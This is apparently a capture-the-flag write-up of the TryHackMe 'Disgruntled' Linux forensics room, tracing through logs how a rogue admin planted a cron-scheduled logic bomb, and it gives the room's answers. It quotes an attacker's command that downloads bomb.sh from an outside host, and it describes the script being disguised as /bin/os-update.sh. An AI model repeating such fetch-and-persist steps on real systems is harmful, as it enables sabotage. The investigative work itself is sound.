# <div align ='center'> [Disgruntled](https://tryhackme.com/room/disgruntled) </div>

<div align='center'>Here’s the machine our disgruntled IT user last worked on. Check if there’s anything our client needs to be worried about.</p>My advice: Look at the privileged commands that were run. That should get you started.</div>

# Introduction
This room is based on Linux commands, focusing on forensics investigations. Fortunately, THM provided a cheat sheet file in Task 2 that can be used to review which commands can be used.

## Question 1
1. The user installed a package on the machine using elevated privileges. According to the logs, what is the full COMMAND?

In this question, I used the command `cat /log/auth.log.1 | grep -i COMMAND` to search a specific log that's quite suspicious.
<div align ='center'>
  <img width="778" height="613" src="https://github.com/user-attachments/assets/86f66560-e566-4482-9568-ed06cf9d17ab" />
</div>

However, to double check, the command `cat /home/cybert/.bash_history` can be used since we have the idea who the user might be.

<div align='center'>
  <img width="741" height="779" alt="image" src="https://github.com/user-attachments/assets/0bc394b4-947f-47b3-8fd0-94c32df953d9" />
</div>

THM is looking at the full COMMAND, let's refer to the 1st screenshot.
```
Answer: /usr/bin/apt install dokuwiki
```

## Question 2
2. What was the present working directory (PWD) when the previous command was run?

Let's review the 1st screenshot, the PWD = is what THM is looking for.

<div align ='center'>
  <img width="778" height="613" src="https://github.com/user-attachments/assets/86f66560-e566-4482-9568-ed06cf9d17ab" />
</div>

```
Answer: /home/cybert
```

## Question 3
3. Which user was created after the package from the previous task was installed?

Using the command `cat /log/auth.log.1 | grep -i adduser` to see what is the user created.

<div align ='center'>
  <img width="785" height="55" alt="image" src="https://github.com/user-attachments/assets/2fe7947e-9920-4798-a0ea-7cab3cf45341" />
</div>

I also checked here in `cat /etc/sudoers`

<div align ='center'>
  <img width="785" height="644" alt="image" src="https://github.com/user-attachments/assets/a47af35f-fa10-4e92-8cf8-7045d2a6b553" />
</div>

```
Answer: it-admin
```
## Question 4
4. A user was then later given sudo priveleges. When was the sudoers file updated? (Format: Month Day HH:MM:SS)

The hint we are given is that to search "visudo". This "visudo" is called when editing the `/etc/sudoers` file. So I used to find the logs again and `grep` the visudo.

<div align='center'>
  <img width="779" height="114" alt="image" src="https://github.com/user-attachments/assets/89ab0194-6e9d-4489-8558-ffbd0373704e" />
</div>

Upon closer inspection, there's 2 logs printed out as an output. Check properly the PWD= to identify which is the answer.

```
Answer: Dec 28 06:27:34
```

## Question 5
5. A script file was opened using the "vi" text editor. What is the name of this file?

So far, 2 users are suspicious. Using the command `cat /log/auth.log.1 | grep -i vi`, I can look through the logs what name of the file has been created.
<div align='center'>
  <img width="786" height="323" alt="image" src="https://github.com/user-attachments/assets/d24d295f-5081-41dd-94be-80f67538c2f2" />
</div>

```
Answer: bomb.sh
```

## Question 6
6. What is the command used that created the file bomb.sh?

So, based on Question 5, it was it-admin that created the file. I will need to look into its bash history to know what command they used to create bomb.sh.
<div align='center'>
  <img width="580" height="255" alt="image" src="https://github.com/user-attachments/assets/d54931de-c67e-41d0-b503-f4b290b8378e" />
</div>

```
Answer: curl 10.10.158.38:8080/bomb.sh --output bomb.sh
```

## Question 7
7. The file was renamed and moved to a different directory. What is the full path of this file now?

The vi text editor can edit and save files to a different location. I need to check out the history of vi by looking for “.viminfo”. To do that, I'll use `cat /home/it-admin/viminfo`.

<div align ='center'>
  <img width="533" height="801" alt="image" src="https://github.com/user-attachments/assets/b8335bac-9a79-4c89-ac48-a72119eaa1b6" />
</div>

```
Answer: /bin/os-update.sh
```

## Question 8
8. When was the file from the previous question last modified? _(Format: Month Day HH:MM)_

The command `stat "%y%" /bin/os-update.sh` will be able to print out the modified the identified full path of the file. </br> Since THM is only asking for the _Month Day HH:MM_, I can disregard the other numbers. 

<div align='center'>
  <img width="770" height="189" alt="image" src="https://github.com/user-attachments/assets/0e00c861-c882-43ef-9d29-0a42eec1c9ca" />
</div>

```
Answer: Dec 28 06:29
```

## Question 9
9. What is the name of the file that will get created when the file from the first question executes?

I will have to look into the file contents to answer this question. I used `nano /bin/os-update.sh` to see what file would it be.
<div align='center'>
  <img width="1138" height="243" alt="image" src="https://github.com/user-attachments/assets/75409685-7b03-4c15-a045-b67f27481747" />
</div>

```
Answer: goodbye.txt
```

## Question 10
10. At what time will the malicious file trigger? _(Format: HH:MM AM/PM)_

`cat /etc/crontab` is the command I used to see details of the malicious file. I am particularly looking at the date of the /bin/os-update.sh

<div align='center'>
  <img width="1290" height="416" alt="image" src="https://github.com/user-attachments/assets/1a1c2525-2c13-41c5-a89d-be0997d188d0" />
</div>

The `# m h dom mon dow` result is the one I'm looking for. Thankfuly, the [website](https://crontab.guru/#0_8) can translate the result easily. Seeing how it operates in 24-time format, I can identify whether it is AM or PM.

<div align='center'>
  <img width="1131" height="729" alt="image" src="https://github.com/user-attachments/assets/cb970401-eefb-42b5-ba9d-9356e8b91857" />
</div>

```
Answer: 08:00 AM
```
---
This concludes the end of this room.
<div align='center'>
  <img width="1182" height="278" alt="image" src="https://github.com/user-attachments/assets/e6f34e77-7812-49e9-96cc-4b39ec2e27df" />
</div>
